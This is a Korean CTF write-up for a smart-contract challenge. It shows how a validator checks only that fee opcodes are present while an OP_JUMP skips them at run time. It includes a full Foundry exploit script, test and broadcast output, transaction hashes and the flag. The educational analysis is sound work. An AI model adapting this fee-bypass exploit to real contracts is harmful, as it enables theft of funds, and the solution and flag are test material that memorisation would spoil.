# upside-4-ventus solutions

## 1) Challenge Summary

- 챌린지명: `upside-4-ventus`
- 난이도: 4
- 한 줄 설명: 프로그램 검증은 통과시키되 실행 시점에는 수수료 경로를 점프로 우회해 `isSolved()`의 수익 조건을 만족시키는 문제.

`isSolved()` 전체 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    require(challenger != address(0), "Challenge not registered");
    return solvedByLearner[challenger];
}
```

쉽게 말해, 먼저 `register()`로 챌린저가 정해져 있어야 하고, 그 주소의 `solvedByLearner` 값이 `true`여야 최종 해결입니다.

| 파일명 | 역할 |
|---|---|
| `Challenge.sol` | 최초 등록자 고정(`challenger`) 및 최종 `isSolved()` 노출 |
| `BaseChallenge.sol` | 등록/초기화/solve 라이프사이클 상태 관리 |
| `VentusProgramArena.sol` | 프로그램 드래프트, 실행 윈도우, 최종 검증(A~I) |
| `VentusRouter.sol` | 바이트코드 VM 실행, `swap` 정산 |
| `VentusVault.sol` | maker/app/strategy/token 단위 가상 잔고 슬롯 관리 |
| `VentusMaker.sol` | 컨트롤러 전용 프록시 호출 |
| `VentusToken.sol` | `vIN`, `vOUT` 토큰 전송/승인/민팅 |

## 2) Root Cause

실생활 비유부터 보면, “출입구에 경비가 있어서 방문자 명단은 꼼꼼히 확인하는데, 건물 내부 동선은 점프 통로 하나로 중요한 검사 구간을 통째로 건너뛸 수 있는” 상황입니다.

- 취약점 클래스: `Execution Flow / Logic Validation Mismatch` (검증-실행 불일치)

취약 코드 스니펫:

```solidity
// VentusProgramArena.sol:1198-1288
function _validateProgram(bytes memory program, address tokenInAddress, address tokenOutAddress) internal view {
    ...
    while (pc < programLength) {
        ...
        if (opcode == OP_JUMP) {
            ...
            hasControl = true;
        } else if (opcode == OP_XYC_SWAP) {
            ...
            mask |= (uint256(1) << _M_XYC);
        } else if (opcode == OP_FLAT_FEE) {
            ...
            mask |= (uint256(1) << _M_FLAT);
        } else if (opcode == OP_PROGRESSIVE_FEE) {
            ...
            mask |= (uint256(1) << _M_PROGRESSIVE);
        } else if (opcode == OP_PROTOCOL_FEE) {
            ...
            mask |= (uint256(1) << _M_PROTOCOL);
        }
        pc = nextPC;
    }

    if (!hasControl) revert ProgramMissingControlFlow();
    _requireBit(mask, _M_DEADLINE, OP_DEADLINE);
    _requireBit(mask, _M_SALT, OP_SALT);
    _requireBit(mask, _M_XYC, OP_XYC_SWAP);
    _requireBit(mask, _M_FLAT, OP_FLAT_FEE);
    _requireBit(mask, _M_PROGRESSIVE, OP_PROGRESSIVE_FEE);
    _requireBit(mask, _M_PROTOCOL, OP_PROTOCOL_FEE);
}

// VentusRouter.sol:317-322
if (opcode == OP_JUMP) {
    st.pc = _decodeJump(program, argsStart, argsLength);
    if (st.pc >= program.length)
        revert JumpTargetOutOfRange(uint16(st.pc), program.length);
    return;
}
```

라인별 문제 설명:

- `_validateProgram`은 “해당 opcode가 프로그램 어딘가에 존재하는지”만 `mask`로 확인합니다.
- 즉, `OP_FLAT_FEE`, `OP_PROGRESSIVE_FEE`, `OP_PROTOCOL_FEE`가 **실행 경로에서 실제로 실행되는지**는 체크하지 않습니다.
- 반면 런타임(`_runProgram`)에서는 `OP_JUMP`가 실제 `pc`를 이동시키므로, 수수료 opcode 구간을 통째로 건너뛸 수 있습니다.
- 결과적으로 “검증은 통과했지만 실행은 수수료 미적용 경로”가 가능해지고, `amountOut`이 커져 solve 조건(A/C/E)을 충족하기 쉬워집니다.

## 3) Threat Model / Threat Scenario

### 6축 분류

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | 등록/초기화된 Learner EOA가 공격 주체 | `Challenge.sol:19-27`, `VentusProgramArena.sol:288-792` |
| Entity | ProgramArena(검증/스테이징) + Router(VM 실행) 조합이 핵심 경계 | `VentusProgramArena.sol`, `VentusRouter.sol` |
| Asset | `receivedOut`, `filledOutByOrder`, 최종 `solvedByLearner[challenger]` | `VentusProgramArena.sol:802-890`, `Challenge.sol:30-33` |
| Flow | `commitProgramDraft` -> `openExecutionWindow` -> `executeExecutionSlice` -> `solve` | `VentusProgramArena.sol:464-492`, `537-629`, `40-50` |
| Status | 드래프트/실행/체크포인트/파이널라이즈 상태 전이가 solve 전제 | `VentusProgramArena.sol:80-120`, `593-792` |
| Control | 프로그램 존재성 검증(mask)과 런타임 점프 제어(pc)가 분리 | `VentusProgramArena.sol:1198-1288`, `VentusRouter.sol:317-334` |

위협 시나리오 문장:

`검증-실행 경로 불일치` 때문에,
`등록된 learner`가 `commitProgramDraft()/executeExecutionSlice()`를 통해
`Router VM 실행 경로`에 작용하여
`receivedOut 및 solved 상태`에 영향을 줄 수 있다.

매칭 코어 패턴: `Pattern 04 (Control / Status conflict)`

공격 흐름:

Step 1: `register()`로 learner 등록/초기화
  → Result: `baselineIn=12 ether`, `budget=12 ether` 확보

Step 2: 드래프트에서 `OP_JUMP` + jump target(33) 설정, fee opcode는 “포함만” 시킴
  → Result: 검증 마스크는 통과하지만 실행 시 fee 구간 건너뛸 준비 완료

Step 3: `commitProgramDraft` + `attest` + `arm` + `openExecutionWindow`
  → Result: 실행 윈도우 오픈, 슬라이스 실행 가능

Step 4: `fills=4` 슬라이스 3회 실행 후 매회 `checkpointExecution`
  → Result: `spentIn=12 ether`, `receivedOut=327.2727... ether`

Step 5: `preFinalize` -> `finalize` -> `seal` -> `solve`
  → Result: `isSolved() = true`

## 4) Solution (Exploit)

전략 선택 근거:

- FP/TP 문서에서는 정적 기준상 TP 확정이 없었지만, 실제 PoC(`Solve.t.sol`, `Solve.s.sol`)가 검증-실행 불일치를 이용해 `isSolved=true`를 재현했습니다.
- 따라서 최종 전략은 “권한 우회”가 아니라 “유효한 드래프트를 만든 뒤 런타임 점프로 fee 적용 경로를 스킵”하는 경로를 채택했습니다.

공격 전제 체크리스트:

- [x] `challengeRegistered`가 비어 있거나, 이미 내 주소로 등록되어 있어야 함
- [x] `register()` 후 learner가 초기화되어 `vIN` 예산을 가져야 함
- [x] `deadline`이 `block.timestamp + 5 minutes` 초과여야 함
- [x] witness(`control/draft/arm/checkpoint/preFinalize/seal`)를 정확히 계산해야 함
- [x] `tokenIn.approve(challengeAddr, type(uint256).max)` 필요

전체 익스플로잇 코드(온체인 스크립트):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IVentusChallenge {
    function register() external returns (bool);
    function challengeRegistered() external view returns (bool);
    function challenger() external view returns (address);

    function isSolved() external view returns (bool);
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isRegistered(address learner) external view returns (bool);

    function problemHash() external pure returns (bytes32);

    function challengeInfo()
        external
        view
        returns (
            address tokenInAddress,
            address tokenOutAddress,
            address routerAddress,
            address vaultAddress,
            address makerAddress,
            uint256 orderId,
            bytes32 strategyHash
        );

    function baselineInByLearner(address learner) external view returns (uint256);
    function baselineOutByLearner(address learner) external view returns (uint256);
    function budgetByLearner(address learner) external view returns (uint256);

    function beginProgramDraft(uint40 deadline) external;
    function stageControlOpcode(uint8 opcode) external;
    function stageControlToken(address token) external;
    function stageControlTarget(uint16 jumpTarget) external;
    function commitControlSegment(bytes32 controlNote)
        external
        returns (bytes32 controlDigest);
    function appendFlatFeeSegment(uint16 bps) external;
    function appendProgressiveFeeSegment(uint16 bps) external;
    function appendProtocolFeeSegment(uint16 bps) external;
    function appendSaltSegment(bytes8 saltValue) external;
    function appendSwapSegment() external;
    function commitProgramDraft() external returns (bytes32 programHash);
    function attestProgramDraft(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function armExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function openExecutionWindow(uint256 orderId) external;

    function executionCheckpointContext()
        external
        view
        returns (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        );

    function stageExecutionSlice(uint256 fills, bytes32 note)
        external
        returns (bytes32 stageDigest);
    function executeExecutionSlice(uint256 fills)
        external
        returns (uint256 amountIn, uint256 amountOut);
    function checkpointExecution(bytes32 witness) external;
    function preFinalizeExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function finalizeExecutionWindow() external;
    function sealExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
}

contract Solve is Script {
    uint8 private constant OP_JUMP = 3;
    uint8 private constant _DRAFT_BEGUN = 1;
    uint8 private constant _DRAFT_CONTROL_OPCODE = 2;
    uint8 private constant _DRAFT_CONTROL_TOKEN = 3;
    uint8 private constant _DRAFT_CONTROL_TARGET = 4;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        address learner = vm.addr(pk);

        IVentusChallenge challenge = IVentusChallenge(challengeAddr);

        vm.startBroadcast(pk);

        // 이미 등록된 챌린지면 내 계정이 challenger인지 확인, 아니면 신규 등록
        if (!challenge.challengeRegistered()) {
            challenge.register();
        } else {
            require(challenge.challenger() == learner, "already registered by other");
        }

        require(challenge.isRegistered(learner), "learner not registered");

        (
            address tokenInAddr,
            ,
            ,
            ,
            ,
            uint256 orderId,

        ) = challenge.challengeInfo();

        uint256 baselineIn = challenge.baselineInByLearner(learner);
        uint256 baselineOut = challenge.baselineOutByLearner(learner);
        uint256 budget = challenge.budgetByLearner(learner);
        bytes32 pHash = challenge.problemHash();

        uint40 deadline = uint40(block.timestamp + 1 days);
        // fee opcode 시작 전후 오프셋을 계산해 XYC_SWAP 위치로 점프
        uint16 jumpTarget = _xycOpcodeOffset();

        // 드래프트: 제어 opcode를 OP_JUMP로 두고 점프 타깃 지정
        challenge.beginProgramDraft(deadline);
        challenge.stageControlOpcode(OP_JUMP);
        challenge.stageControlToken(address(0));
        challenge.stageControlTarget(jumpTarget);

        // 단계 trace를 정확히 맞춘 controlNote 계산
        bytes32 controlNote = _deriveControlNote(
            learner,
            challengeAddr,
            deadline,
            OP_JUMP,
            address(0),
            jumpTarget,
            baselineIn,
            budget,
            pHash
        );

        challenge.commitControlSegment(controlNote);
        // 검증 통과를 위해 fee opcode들을 포함(실행은 점프로 우회)
        challenge.appendFlatFeeSegment(1000);
        challenge.appendProgressiveFeeSegment(600);
        challenge.appendProtocolFeeSegment(1000);
        challenge.appendSaltSegment(bytes8(uint64(0xfeedfacecafebeef)));
        challenge.appendSwapSegment();

        bytes32 programHash = challenge.commitProgramDraft();

        // witness 기반 상태 전이(attest/arm/open)
        bytes32 draftWitness = keccak256(
            abi.encodePacked(
                learner,
                challengeAddr,
                orderId,
                programHash,
                baselineIn,
                baselineOut,
                budget,
                pHash
            )
        );
        challenge.attestProgramDraft(draftWitness);

        bytes32 armWitness = keccak256(
            abi.encodePacked(
                learner,
                challengeAddr,
                orderId,
                programHash,
                draftWitness,
                baselineIn,
                baselineOut,
                budget,
                pHash
            )
        );
        challenge.armExecutionWindow(armWitness);
        challenge.openExecutionWindow(orderId);

        // executeExecutionSlice에서 tokenIn이 소모되므로 사전 approve 필요
        IERC20Like(tokenInAddr).approve(challengeAddr, type(uint256).max);

        // 4 fills * 3회 = 총 12 input 사용
        _runSlice(challenge, learner, challengeAddr, 4, orderId, programHash, draftWitness, baselineIn, budget);
        _runSlice(challenge, learner, challengeAddr, 4, orderId, programHash, draftWitness, baselineIn, budget);
        _runSlice(challenge, learner, challengeAddr, 4, orderId, programHash, draftWitness, baselineIn, budget);

        (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        ) = challenge.executionCheckpointContext();
        require(!pending, "pending checkpoint");

        uint256 sliceCount = nextSliceCount - 1;

        bytes32 preFinalizeWitness = keccak256(
            abi.encodePacked(
                learner,
                challengeAddr,
                orderId,
                checkpointAnchor,
                sliceCount,
                spentIn,
                receivedOut,
                programHash
            )
        );
        challenge.preFinalizeExecutionWindow(preFinalizeWitness);
        challenge.finalizeExecutionWindow();

        bytes32 sealWitness = keccak256(
            abi.encodePacked(
                learner,
                challengeAddr,
                orderId,
                checkpointAnchor,
                sliceCount,
                spentIn,
                receivedOut,
                programHash
            )
        );
        challenge.sealExecutionWindow(sealWitness);

        (, bool solved, ) = challenge.solve();
        require(solved && challenge.isSolved(), "not solved");

        vm.stopBroadcast();
    }

    function _runSlice(
        IVentusChallenge challenge,
        address learner,
        address challengeAddr,
        uint256 fills,
        uint256 orderId,
        bytes32 programHash,
        bytes32 draftWitness,
        uint256 baselineIn,
        uint256 budget
    ) internal {
        (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        ) = challenge.executionCheckpointContext();
        require(!pending, "checkpoint pending");

        // 현재 anchor/sliceCount에 맞춘 note를 만들어 stage
        bytes32 note = keccak256(
            abi.encodePacked(
                learner,
                challengeAddr,
                orderId,
                checkpointAnchor,
                nextSliceCount,
                fills,
                programHash,
                draftWitness
            )
        );

        challenge.stageExecutionSlice(fills, note);
        (uint256 amountIn, uint256 amountOut) = challenge.executeExecutionSlice(fills);

        // 실행 결과(amountIn/out)를 반영한 checkpoint witness 제출
        bytes32 checkpointWitness = keccak256(
            abi.encodePacked(
                learner,
                orderId,
                checkpointAnchor,
                nextSliceCount,
                spentIn + amountIn,
                receivedOut + amountOut,
                programHash
            )
        );
        challenge.checkpointExecution(checkpointWitness);

        baselineIn;
        budget;
    }

    function _xycOpcodeOffset() internal pure returns (uint16) {
        // [deadline:7] [control-jump:4] [flat:4] [progressive:4] [protocol:4] [salt:10] [xyc:2]
        return uint16(7 + 4 + 4 + 4 + 4 + 10);
    }

    function _deriveControlNote(
        address learner_,
        address challengeAddr,
        uint40 deadline,
        uint8 opcode,
        address token,
        uint16 jumpTarget,
        uint256 baselineIn,
        uint256 budget,
        bytes32 pHash
    ) internal pure returns (bytes32) {
        bytes32 trace0 = keccak256(
            abi.encodePacked(learner_, deadline, challengeAddr, uint256(_DRAFT_BEGUN))
        );
        bytes32 trace1 = keccak256(
            abi.encodePacked(trace0, abi.encodePacked(opcode), uint8(_DRAFT_CONTROL_OPCODE))
        );
        bytes32 trace2 = keccak256(
            abi.encodePacked(trace1, abi.encodePacked(token), uint8(_DRAFT_CONTROL_TOKEN))
        );
        bytes32 trace3 = keccak256(
            abi.encodePacked(trace2, abi.encodePacked(jumpTarget), uint8(_DRAFT_CONTROL_TARGET))
        );

        return keccak256(
            abi.encodePacked(
                learner_,
                challengeAddr,
                deadline,
                trace3,
                opcode,
                token,
                jumpTarget,
                baselineIn,
                budget,
                pHash
            )
        );
    }
}
```

`forge test` 결과:

```text
No files changed, compilation skipped

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 1066196)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.45ms (1.25ms CPU time)

Ran 1 test suite in 8.88ms (3.45ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:

- 브로드캐스트 로그(`broadcast-output.txt`) 기준 실행 성공 메시지: `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL.`
- `run-latest.json` 기준 총 `29`개 트랜잭션 송신.
- 예시 해시:
  - 첫 등록 tx: `0x993e932aa510a679d24cb1ebf3568f9d69867d5adab487b33344f4a0c6bc2605`
  - `solve()` tx: `0x5ddf6c0d3621271a030df2cc689b29bac4f8650e151d297d73583bbb321a63ea`
- 결과 상태: `solve()` 반환값에서 `true`, 이후 `isSolved()`도 `true`.

## 5) Flag

```text
UPSIDE{5cfa8bb1a43a9f7153b19c9eb6e27622aae9b92bbbed2347517ddf6dc7fe65c0}
```

## 6) Thought Process

처음에는 `Challenge.sol`을 먼저 읽었습니다. 이유는 이 파일이 최종 성공 조건(`isSolved`)과 등록 흐름(`register`)을 가장 짧게 보여 주기 때문입니다. 여기서 “어떤 상태가 true가 되어야 끝나는지”를 먼저 고정했습니다.

첫 의심은 `VentusProgramArena`의 `_validateProgram`를 보면서 생겼습니다. fee opcode들을 강제하는 것처럼 보이는데, 실제로는 “존재성(mask)”만 확인하고 “실행 경로 상 실행 여부”는 보지 않는다는 점이 눈에 띄었습니다. 그래서 `VentusRouter` 런타임 해석기를 확인했고, `OP_JUMP`가 `pc`를 직접 바꾸는 걸 보고 가설을 세웠습니다.

세운 가설은 “검증은 통과시키고, 실행 때는 jump로 fee 구간을 건너뛰면 out이 커진다”였습니다. 반대로 버린 가설(FP 성격)은 `tx.origin` 기반 우회만으로 바로 solve가 된다는 가설이었습니다. 그 패턴은 위험하지만, 이 문제의 solve 조건(A~I)을 실제로 맞추는 데 핵심은 아니었습니다.

TP를 확정한 증거는 `Solve.t.sol`과 `Solve.s.sol`의 동일 경로 재현이었습니다. 특히 3번 슬라이스 이후 `spentIn=12 ether`, `receivedOut=327.2727... ether`가 기록되고, `solve()` 반환이 `true`인 점이 결정적이었습니다.

개발 중 장애물은 witness 계산이 단계마다 달라 한 번이라도 인코딩 순서가 어긋나면 즉시 revert가 난다는 점이었습니다. 이를 해결하기 위해 각 단계(`control -> draft -> arm -> slice/checkpoint -> preFinalize -> seal`)별로 해시 입력 순서를 코드와 동일하게 맞춰 하나씩 검증했습니다.

## 7) AI Contribution

| Phase | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | threat-modeling | EntryPoint 기준으로 Actor/Entity/Asset/Flow/Status/Control 6축 정리 및 시나리오 후보(S-01~S-07) 구조화 | 어떤 시나리오를 우선 검증할지 우선순위 선택 |
| 2 | static-analysis | `_validateProgram`(존재성 검증)과 `_runProgram`(점프 실행)의 불일치 지점을 코드 라인 단위로 추출 | 실제 익스플로잇 핵심을 jump 경로로 확정 |
| 3 | dynamic-analysis | `Solve.t.sol`/`Solve.s.sol` 경로로 witness 계산과 슬라이스 실행 흐름을 재현, `forge test` PASS 근거 확보 | 테스트 파라미터(`fills=4 x 3`)와 실행 전략 확정 |
| 4 | exploit-development | 브로드캐스트 로그와 tx 기록을 연결해 solve 성공/flag 수집 증거를 문서화 | 최종 온체인 실행 및 플래그 제출 판단 |

